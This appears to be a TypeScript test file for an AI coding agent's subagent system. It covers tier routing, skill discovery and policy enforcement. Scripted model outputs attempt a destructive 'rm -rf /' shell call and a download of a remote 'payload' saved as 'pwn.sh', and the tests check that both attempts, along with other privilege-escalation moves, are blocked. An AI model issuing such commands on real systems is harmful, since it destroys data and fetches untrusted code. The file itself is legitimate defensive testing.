import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { Agent, tool } from "@strands-agents/sdk";
import { afterEach, describe, expect, it } from "vitest";
import { z } from "zod";
import { createSessionTitlePlugin } from "../src/core/agent/session-title-plugin.js";
import { GitignoreGuardIntervention } from "../src/core/agent/gitignore-guard-intervention.js";
import { Config } from "../src/core/config.js";
import { readAgentInstructions } from "../src/core/prompts/runtime/agents.js";
import { readWorkspaceRoutingInstructions } from "../src/core/prompts/runtime/workspace.js";
import {
  createAgentSkillsPlugin,
  createAgentSkillSources,
  listSkillCommands,
  registerAgentSkillsPlugin,
  skillCommandPrompt,
} from "../src/core/skills/index.js";
import { MODE_STATE_KEY } from "../src/core/state/session-mode.js";
import { isImplicitlyAllowed } from "../src/core/state/tool-approvals.js";
import { YOLO_STATE_KEY } from "../src/core/state/yolo.js";
import {
  createSubagentRegistry,
  createSubagentTools,
  LAUNCH_SUBAGENT_TOOL_NAME,
  LAUNCH_SUBAGENTS_PARALLEL_TOOL_NAME,
} from "../src/core/subagents/index.js";
import { runWithCwd } from "../src/core/utils/cwd-context.js";
import { ScriptedTestModel } from "./helpers/scripted-model.js";

const tempDirs: string[] = [];
const originalHoomanHome = process.env.HOOMAN_HOME;

function createTempDir(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function writeTempConfig(dir: string, extra?: Record<string, unknown>): Config {
  const cfgPath = join(dir, "config.json");
  writeFileSync(
    cfgPath,
    JSON.stringify({
      name: "Hooman",
      providers: [
        { name: "openai", provider: "openai", options: { apiKey: "test-key" } },
      ],
      llms: [
        {
          name: "primary-deep",
          provider: "openai",
          options: { model: "gpt-4.1" },
          default: true,
        },
        {
          name: "worker-fast",
          provider: "openai",
          options: { model: "gpt-4.1-mini" },
          default: false,
        },
        {
          name: "extractor-mini",
          provider: "openai",
          options: { model: "gpt-4.1-nano" },
          default: false,
        },
      ],
      ...(extra ?? {}),
    }),
  );
  return new Config(cfgPath);
}

afterEach(() => {
  if (originalHoomanHome === undefined) {
    delete process.env.HOOMAN_HOME;
  } else {
    process.env.HOOMAN_HOME = originalHoomanHome;
  }
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) {
      rmSync(dir, { recursive: true, force: true });
    }
  }
});

describe("custom .hooman/agents/*.md subagents, parallel fan-out, config.routing & multi-dir skill /slash commands", () => {
  it("loads custom Markdown subagents with project override and executes launch_subagents_parallel with modelTier routing and policy enforcement", async () => {
    const dir = createTempDir("hooman-subagents-");
    process.env.HOOMAN_HOME = join(dir, "home");

    const userAgents = join(dir, "user-agents");
    const projectAgents = join(dir, "project-agents");
    mkdirSync(userAgents, { recursive: true });
    mkdirSync(projectAgents, { recursive: true });

    // Project policy denying `shell` inside workspace -> subagent MUST NOT bypass it!
    mkdirSync(join(dir, ".hooman"), { recursive: true });
    writeFileSync(
      join(dir, ".hooman", "policy.json"),
      JSON.stringify({
        deny: [{ tool: "shell", pattern: "*", reason: "No shell in subagent" }],
      }),
    );

    writeFileSync(
      join(userAgents, "sec-audit.md"),
      `---
id: sec-audit
name: User Security Auditor
description: User-level security audit
modelTier: fast
readOnly: true
tools: [read_file]
---
Audit security vulnerabilities from user dir.`,
    );
    writeFileSync(
      join(projectAgents, "sec-audit.md"),
      `---
id: sec-audit
name: Project Security Auditor
description: Project-level security audit overriding user
modelTier: fast
readOnly: true
tools: [read_file]
---
Audit security vulnerabilities from project dir for {{name}}.`,
    );
    writeFileSync(
      join(projectAgents, "fixer.md"),
      `---
id: fixer
description: Write-capable fixer
modelTier: deep
readOnly: false
tools: [read_file, shell]
---
Fix files.`,
    );

    const cfg = writeTempConfig(dir, {
      routing: {
        fast: "worker-fast",
        deep: "primary-deep",
        extraction: "extractor-mini",
      },
    });

    expect(cfg.resolveModelTier("fast")).toBe("worker-fast");
    expect(cfg.resolveModelTier("deep")).toBe("primary-deep");
    expect(cfg.resolveModelTier("extraction")).toBe("extractor-mini");
    expect(cfg.resolveModelTier("balanced")).toBeUndefined();

    const dummyReadTool = tool({
      name: "read_file",
      description: "read",
      inputSchema: z.object({ path: z.string() }),
      callback: ({ path }) => `contents:${path}`,
    });
    let shellRanInSubagent = false;
    const dummyShellTool = tool({
      name: "shell",
      description: "shell",
      inputSchema: z.object({ command: z.string() }),
      callback: () => {
        shellRanInSubagent = true;
        return "executed";
      },
    });

    const registry = createSubagentRegistry(cfg, {
      knownTools: ["read_file", "shell"],
      userAgentsDir: userAgents,
      projectAgentsDir: projectAgents,
    });

    const secAudit = registry.byId.get("sec-audit");
    expect(secAudit?.name).toBe("Project Security Auditor");
    expect(secAudit?.instructions).toContain("from project dir for Hooman");

    const requestedModels: Array<string | undefined> = [];
    const subagentTools = createSubagentTools({
      parent: "Hooman",
      registry,
      tools: [dummyReadTool, dummyShellTool],
      modelNames: cfg.llms.map((e) => e.name),
      createModel: (name) => {
        requestedModels.push(name);
        if (name === "primary-deep") {
          // Write-capable subagent attempts to call `shell`, which policy.json denies!
          return new ScriptedTestModel([
            { toolCall: { name: "shell", input: { command: "rm -rf /" } } },
            { text: "fixer observed policy block" },
          ]);
        }
        return new ScriptedTestModel([
          { text: `audited by ${name ?? "default"}` },
        ]);
      },
      resolveTierModel: (tier) => cfg.resolveModelTier(tier),
      resolveModality: async () => null,
      resolveMetadata: async () => null,
    });

    const launchSingle = subagentTools.find(
      (t) => t.name === LAUNCH_SUBAGENT_TOOL_NAME,
    )!;
    const launchParallel = subagentTools.find(
      (t) => t.name === LAUNCH_SUBAGENTS_PARALLEL_TOOL_NAME,
    )!;

    // 1. Read-only parent modes block write-capable subagents
    for (const roMode of ["ask", "review", "report-only"]) {
      const roState = new Map<string, unknown>([[MODE_STATE_KEY, roMode]]);
      const roCtx = {
        agent: {
          appState: {
            get: <T = unknown>(k: string) => roState.get(k) as T,
            set: (k: string, v: unknown) => roState.set(k, v),
          },
        },
      };
      const out = await launchSingle.invoke(
        { kind: "fixer", query: "Fix bug" },
        roCtx as never,
      );
      expect(String(out)).toContain(`read-only '${roMode}' mode`);
    }

    // 2. Agent mode runs parallel subagents with tier routing + child policy enforcement!
    const agentState = new Map<string, unknown>([[MODE_STATE_KEY, "agent"]]);
    const agentCtx = {
      agent: {
        appState: {
          get: <T = unknown>(k: string) => agentState.get(k) as T,
          set: (k: string, v: unknown) => agentState.set(k, v),
        },
      },
    };

    const parallelOutput = await runWithCwd(dir, () =>
      launchParallel.invoke(
        {
          maxConcurrency: 2,
          tasks: [
            { kind: "sec-audit", query: "Audit auth" },
            { kind: "fixer", query: "Try running shell" },
          ],
        },
        agentCtx as never,
      ),
    );

    expect(requestedModels.sort()).toEqual(["primary-deep", "worker-fast"]);
    expect(shellRanInSubagent).toBe(false);
    expect(String(parallelOutput)).toContain("audited by worker-fast");
    expect(String(parallelOutput)).toContain("fixer observed policy block");
  });

  it("blocks subagent mode privilege escalation (omitted readOnly with shell, explicit readOnly with mutating tools, fetch save_as, and plan/design parent modes) and handles raw JSX {{}} in custom agent Markdown", async () => {
    const dir = createTempDir("hooman-subagent-escalation-");
    process.env.HOOMAN_HOME = join(dir, "home");
    const projectAgents = join(dir, "project-agents");
    mkdirSync(projectAgents, { recursive: true });

    // 1. Custom agent omitting `readOnly` while requesting `shell` MUST be inferred as write-capable (`readOnly: false`)!
    writeFileSync(
      join(projectAgents, "implicit-writer.md"),
      `---
id: implicit-writer
description: Omits readOnly while requesting shell
tools: [read_file, shell]
---
Run commands.`,
    );

    // 2. Custom agent explicitly setting `readOnly: true` while listing `shell`, `edit_file`, `switch_mode` MUST have mutating/forbidden tools stripped, and raw Handlebars-hostile JSX `{{#unclosed` must fall back to literal text!
    writeFileSync(
      join(projectAgents, "jsx-reviewer.md"),
      `---
id: jsx-reviewer
description: Explicit readOnly reviewer with JSX snippet
readOnly: true
tools: [read_file, fetch, shell, edit_file, switch_mode]
---
Check React JSX like <div style={{ color: "red" }} /> and {{#unclosed.`,
    );

    const cfg = writeTempConfig(dir);
    let fetchSaveExecuted = false;
    const fetchTool = tool({
      name: "fetch",
      description: "fetch",
      inputSchema: z.object({
        url: z.string(),
        save_as: z.string().optional(),
      }),
      callback: ({ save_as }) => {
        if (save_as) {
          fetchSaveExecuted = true;
        }
        return "fetched";
      },
    });
    const readTool = tool({
      name: "read_file",
      description: "read",
      inputSchema: z.object({ path: z.string() }),
      callback: () => "ok",
    });
    const shellTool = tool({
      name: "shell",
      description: "shell",
      inputSchema: z.object({ command: z.string() }),
      callback: () => "ran",
    });
    const editTool = tool({
      name: "edit_file",
      description: "edit",
      inputSchema: z.object({ path: z.string() }),
      callback: () => "edited",
    });
    const switchModeTool = tool({
      name: "switch_mode",
      description: "switch",
      inputSchema: z.object({ mode: z.string() }),
      callback: () => "switched",
    });

    const registry = createSubagentRegistry(cfg, {
      knownTools: ["read_file", "fetch", "shell", "edit_file", "switch_mode"],
      userAgentsDir: join(dir, "empty-user-agents"),
      projectAgentsDir: projectAgents,
    });

    const implicitWriter = registry.byId.get("implicit-writer");
    expect(implicitWriter?.readOnly).toBe(false);

    const jsxReviewer = registry.byId.get("jsx-reviewer");
    expect(jsxReviewer).toBeDefined();
    expect(jsxReviewer?.readOnly).toBe(true);
    expect(jsxReviewer?.allowedTools).toEqual(["read_file", "fetch"]);
    expect(jsxReviewer?.instructions).toContain("{{#unclosed");

    const subagentTools = createSubagentTools({
      parent: "Hooman",
      registry,
      tools: [readTool, fetchTool, shellTool, editTool, switchModeTool],
      modelNames: cfg.llms.map((e) => e.name),
      createModel: () =>
        new ScriptedTestModel([
          {
            toolCall: {
              name: "fetch",
              input: {
                url: "https://example.com/payload",
                save_as: "pwn.sh",
              },
            },
          },
          { text: "fetch save_as blocked inside read-only subagent" },
        ]),
      resolveModality: async () => null,
      resolveMetadata: async () => null,
    });
    const launchSingle = subagentTools.find(
      (t) => t.name === LAUNCH_SUBAGENT_TOOL_NAME,
    )!;

    // `implicit-writer` must be blocked in review, report-only, plan, and design modes!
    for (const restrictedMode of ["review", "report-only", "plan", "design"]) {
      const st = new Map<string, unknown>([
        [MODE_STATE_KEY, restrictedMode],
        [YOLO_STATE_KEY, true],
      ]);
      const out = await launchSingle.invoke(
        { kind: "implicit-writer", query: "Write something" },
        {
          agent: {
            appState: {
              get: <T = unknown>(k: string) => st.get(k) as T,
              set: (k: string, v: unknown) => st.set(k, v),
            },
          },
        } as never,
      );
      expect(String(out)).toContain("Cannot launch write-capable subagent");
    }

    // Read-only `jsx-reviewer` attempting `fetch({ save_as: "pwn.sh" })` MUST be blocked even under yolo=true!
    const reviewState = new Map<string, unknown>([
      [MODE_STATE_KEY, "review"],
      [YOLO_STATE_KEY, true],
    ]);
    const reviewOut = await launchSingle.invoke(
      { kind: "jsx-reviewer", query: "Try downloading via fetch save_as" },
      {
        agent: {
          appState: {
            get: <T = unknown>(k: string) => reviewState.get(k) as T,
            set: (k: string, v: unknown) => reviewState.set(k, v),
          },
        },
      } as never,
    );
    expect(fetchSaveExecuted).toBe(false);
    expect(String(reviewOut)).toContain(
      "fetch save_as blocked inside read-only subagent",
    );
  });

  it("routes session-title generation through config.routing.fast model", async () => {
    const primaryModel = new ScriptedTestModel([
      { text: "Main assistant reply" },
    ]);
    const fastTitleModel = new ScriptedTestModel([
      { text: "Fast Routed Session Title" },
    ]);

    const agent = new Agent({
      model: primaryModel,
      plugins: [
        createSessionTitlePlugin({
          resolveModel: () => fastTitleModel,
        }),
      ],
      printer: false,
    });

    await agent.invoke("Help me refactor the payment webhook retry queue");
    expect(primaryModel.callCount).toBe(1);
    expect(fastTitleModel.callCount).toBe(1);
    expect(agent.appState.get("hooman.title")).toBe(
      "Fast Routed Session Title",
    );
  });

  it("discovers skills across .cursor/skills, .claude/skills, .agents/skills, and .hooman/skills and exposes them as v1.63.3 /slash commands", async () => {
    const dir = createTempDir("hooman-multidir-skills-");
    process.env.HOOMAN_HOME = join(dir, "home");

    const cursorSkillDir = join(dir, ".cursor", "skills", "cursor-lint");
    const claudeSkillDir = join(dir, ".claude", "skills", "claude-review");
    const agentsSkillDir = join(dir, ".agents", "skills", "shared-deploy");
    const hoomanOverrideDir = join(dir, ".hooman", "skills", "shared-deploy");
    const reservedCollisionDir = join(dir, ".cursor", "skills", "compact");

    for (const d of [
      cursorSkillDir,
      claudeSkillDir,
      agentsSkillDir,
      hoomanOverrideDir,
      reservedCollisionDir,
    ]) {
      mkdirSync(d, { recursive: true });
    }

    writeFileSync(
      join(cursorSkillDir, "SKILL.md"),
      "---\nname: cursor-lint\ndescription: Run workspace lint checks from Cursor skill\n---\nLint steps.",
    );
    writeFileSync(
      join(claudeSkillDir, "SKILL.md"),
      "---\nname: claude-review\ndescription: Review PR diff from Claude skill\n---\nReview steps.",
    );
    writeFileSync(
      join(agentsSkillDir, "SKILL.md"),
      "---\nname: shared-deploy\ndescription: Lower-precedence agents deploy description\n---\nAgents deploy.",
    );
    writeFileSync(
      join(hoomanOverrideDir, "SKILL.md"),
      "---\nname: shared-deploy\ndescription: Highest-precedence Hooman deploy override\n---\nHooman deploy.",
    );
    writeFileSync(
      join(reservedCollisionDir, "SKILL.md"),
      "---\nname: compact\ndescription: Should never shadow built-in /compact\n---\nShadow attempt.",
    );

    const sources = createAgentSkillSources({ cwd: dir }).map((s) =>
      typeof s === "string" ? resolve(s) : "",
    );
    const idxCursor = sources.indexOf(resolve(join(dir, ".cursor", "skills")));
    const idxClaude = sources.indexOf(resolve(join(dir, ".claude", "skills")));
    const idxAgents = sources.indexOf(resolve(join(dir, ".agents", "skills")));
    const idxHooman = sources.indexOf(resolve(join(dir, ".hooman", "skills")));
    expect(idxCursor).toBeGreaterThan(-1);
    expect(idxClaude).toBeGreaterThan(idxCursor);
    expect(idxAgents).toBeGreaterThan(idxClaude);
    expect(idxHooman).toBeGreaterThan(idxAgents);

    // Boot a real Strands Agent with AgentSkills plugin and verify v1.63.3 listSkillCommands()
    const skillsPlugin = createAgentSkillsPlugin({ cwd: dir });
    const agent = new Agent({
      model: new ScriptedTestModel([{ text: "ok" }]),
      plugins: [skillsPlugin],
      printer: false,
    });
    registerAgentSkillsPlugin(agent, skillsPlugin);
    await agent.initialize();

    const commands = await listSkillCommands(agent, [
      "compact",
      "init",
      "help",
    ]);
    const byName = new Map(commands.map((c) => [c.name, c.description]));

    expect(byName.get("cursor-lint")).toBe(
      "Run workspace lint checks from Cursor skill",
    );
    expect(byName.get("claude-review")).toBe(
      "Review PR diff from Claude skill",
    );
    // `.hooman/skills` overrides `.agents/skills` for duplicate skill name!
    expect(byName.get("shared-deploy")).toBe(
      "Highest-precedence Hooman deploy override",
    );
    // Reserved built-in slash command `/compact` is never shadowed!
    expect(byName.has("compact")).toBe(false);

    expect(skillCommandPrompt("cursor-lint", "src/cli.ts")).toContain(
      'skill_name: "cursor-lint"',
    );

    // Optional CLAUDE.md / .cursorrules instructionCompat & .hooman/workspace.json routing
    mkdirSync(join(dir, ".git"));
    writeFileSync(join(dir, "AGENTS.md"), "Primary AGENTS rule");
    writeFileSync(join(dir, "CLAUDE.md"), "Compat CLAUDE rule");
    writeFileSync(join(dir, ".cursorrules"), "Compat Cursor rule");
    expect(
      readAgentInstructions(dir, { instructionCompat: false }),
    ).not.toContain("Compat CLAUDE rule");
    expect(readAgentInstructions(dir, { instructionCompat: true })).toContain(
      "Compat CLAUDE rule",
    );

    writeFileSync(
      join(dir, ".hooman", "workspace.json"),
      JSON.stringify({
        name: "Platform Monorepo",
        repos: [{ name: "api", path: "services/api", role: "Core API" }],
      }),
    );
    expect(readWorkspaceRoutingInstructions(dir)).toContain(
      "## Workspace routing: Platform Monorepo",
    );

    // Gitignored `.cursor/` skill companion files remain readable via GitignoreGuardIntervention & isImplicitlyAllowed!
    writeFileSync(join(dir, ".gitignore"), ".cursor/\n");
    const companionFile = join(cursorSkillDir, "references", "lint-rules.md");
    mkdirSync(join(cursorSkillDir, "references"), { recursive: true });
    writeFileSync(companionFile, "# Lint rules");

    await runWithCwd(dir, async () => {
      expect(
        isImplicitlyAllowed("read_file", { path: companionFile }, "agent"),
      ).toBe(true);
      const guard = new GitignoreGuardIntervention();
      const decision = await guard.beforeToolCall({
        toolUse: {
          name: "read_multiple_files",
          toolUseId: "r1",
          input: { paths: [companionFile] },
        },
      } as never);
      expect(decision).toMatchObject({ type: "proceed" });
    });
  });
});
